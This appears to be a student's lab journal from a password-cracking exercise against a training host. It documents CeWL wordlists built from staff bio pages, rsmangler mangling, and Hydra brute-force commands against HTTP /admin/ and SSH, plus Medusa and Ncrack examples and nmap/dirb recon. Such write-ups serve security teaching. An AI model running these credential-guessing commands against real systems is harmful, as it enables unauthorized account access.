### Password Guessing & Cracking – Lab Journal

This page documents my workflow and notes from Lab 5.1 on password guessing and cracking against `10.0.5.21` (`bios.shire.org`).

---

## CEWL – Custom Wordlists

**Purpose**

- **CEWL** crawls a target website and extracts words to build **context-specific wordlists** for password guessing.

**Commands Used**

Per-user bios pages:

```bash
cewl -d 1 --with-numbers -m 5 -w frodo.txt   http://10.0.5.21/bios/frodo
cewl -d 1 --with-numbers -m 5 -w bilbo.txt   http://10.0.5.21/bios/bilbo
cewl -d 1 --with-numbers -m 5 -w pippin.txt  http://10.0.5.21/bios/pippin
cewl -d 1 --with-numbers -m 5 -w samwise.txt http://10.0.5.21/bios/samwise
```

**Key Options**

- **`-d 1`**: crawl depth of 1 (only the page and immediate links, prevents pulling all bios into every list).
- **`--with-numbers`**: keep words that contain numbers (useful for years or numeric patterns).
- **`-m 5`**: minimum word length (skip very short words).
- **`-w <file>`**: output wordlist file.

**Post-Processing**

Extracted likely **Proper Nouns** for each user:

```bash
grep -E '^[A-Z][a-z]+' frodo.txt   | sort -u > frodo_trimmed.txt
grep -E '^[A-Z][a-z]+' bilbo.txt   | sort -u > bilbo_trimmed.txt
grep -E '^[A-Z][a-z]+' pippin.txt  | sort -u > pippin_trimmed.txt
grep -E '^[A-Z][a-z]+' samwise.txt | sort -u > samwise_trimmed.txt

wc -l *_trimmed.txt
```

---

## rsmangler – Mangling Wordlists

**Purpose**

- **rsmangler** takes a small set of meaningful words (names, places, etc.) and generates **obfuscated password candidates** (leet variants, added digits/years, capitalization changes, and so on).

**Source Lists**

For each user, I manually chose **4–5 highly relevant words** from the trimmed CEWL output and saved to `*_source.txt`, one word per line with a blank line at the end, for example:

```text
Baggins
Brandybuck
Brandywine
Buckland
Drogo

```

**Commands Used**

```bash
rsmangler -f frodo_source.txt   -m 9 -x 12 > frodo_mangled.txt
rsmangler -f bilbo_source.txt   -m 9 -x 12 > bilbo_mangled.txt
rsmangler -f pippin_source.txt  -m 9 -x 12 > pippin_mangled.txt
rsmangler -f samwise_source.txt -m 9 -x 12 > samwise_mangled.txt

wc -l *_mangled.txt
```

**Key Options**

- **`-f <file>`**: input wordlist (each line is a base word to mangle).
- **`-m 9`**: minimum output length of 9 characters.
- **`-x 12`**: maximum output length of 12 characters.

This kept each mangled list under ~1,500 lines, which is small enough for quick online attacks but still diverse.

---

## Issues Encountered & Resolutions

- **CEWL lists looked identical across users**
  - **Cause**: Using larger crawl depths caused CEWL to follow links and pull **all bios into each list**.
  - **Fix**: Switched to `-d 1` and targeted each **specific bio URL**, then filtered and trimmed again.

- **rsmangler outputs too large**
  - **Cause**: Starting with too many source words.
  - **Fix**: Limited each `*_source.txt` to the **4–5 most distinctive words** and constrained length with `-m 9 -x 12`.

- **HTTP password false positive risk**
  - **Note**: The target required the **trailing slash** on the protected directory.
  - **Fix**: Always used `/admin/` in Hydra, not `/admin`.

- **Verifying tool results**
  - After Hydra found candidate passwords, I confirmed them **manually in a browser or via SSH** to ensure they were real and not tool artifacts.

---

## Password Guessing Tools

### Hydra

**Use Cases in This Lab**

- HTTP Basic/Digest authentication against `/admin/`.
- SSH login attempts on `10.0.5.21`.

**HTTP Example**

```bash
hydra -l bilbo -P bilbo_mangled.txt 10.0.5.21 http-get /admin/
```

- **`-l`**: single username.
- **`-P`**: password list.
- **`http-get /admin/`**: HTTP module and path; the trailing `/` is important on this target.

**SSH Examples**

```bash
hydra -l frodo.baggins  -P frodo_mangled.txt   10.0.5.21 ssh
hydra -l bilbo.baggins  -P bilbo_mangled.txt   10.0.5.21 ssh
hydra -l samwise.gamgee -P samwise_mangled.txt 10.0.5.21 ssh
```

- **`ssh`**: module for SSH on port 22 (default).
- Successful attempts show a line similar to:

```text
login: <username>  password: <password>
```

**Combined Lists**

When per-user lists were not enough, I combined them:

```bash
cat frodo_mangled.txt bilbo_mangled.txt pippin_mangled.txt samwise_mangled.txt | sort -u > all_mangled.txt
hydra -l frodo -P all_mangled.txt 10.0.5.21 http-get /admin/
```

### Medusa / Ncrack (Notes)

I primarily used **Hydra** for this lab, but also noted:

- **Medusa**
  - Fast parallel login cracker, similar syntax to Hydra.
  - Supports many protocols (SSH, FTP, HTTP, etc.).
  - Example SSH usage:

    ```bash
    medusa -h 10.0.5.21 -u frodo.baggins -P frodo_mangled.txt -M ssh
    ```

- **Ncrack**
  - Focused on network authentication services with flexible timing options.
  - Example SSH usage:

    ```bash
    ncrack -p 22 --user frodo.baggins -P frodo_mangled.txt 10.0.5.21
    ```

For this specific lab, **Hydra was sufficient** and was the main tool used for both HTTP and SSH.

---

## Summary of Workflow

- **Recon**
  - Used `nslookup` with the Shire DNS server to map `10.0.5.21` to its hostname.
  - Scanned with `nmap -sS -sV -Pn 10.0.5.21` to find open TCP services (SSH and HTTP).
  - Enumerated hidden web paths with `dirb http://10.0.5.21/ -r` and found `/admin/`.

- **Wordlist Generation**
  - Ran **CEWL** against each staff bio to build per-user wordlists.
  - Filtered to Proper Nouns and created small per-user source lists.

- **Mangling**
  - Ran **rsmangler** with `-m 9 -x 12` to generate realistic password candidates.
  - Kept lists under ~1,500 entries for speed.

- **Password Guessing**
  - Used **Hydra http-get** against `/admin/` with per-user lists to find HTTP passwords.
  - Reused the same or similar credentials for **SSH Hydra** attacks using `first.lastname` usernames.
  - Validated every success by logging in via browser (HTTP) or `ssh` (SSH).

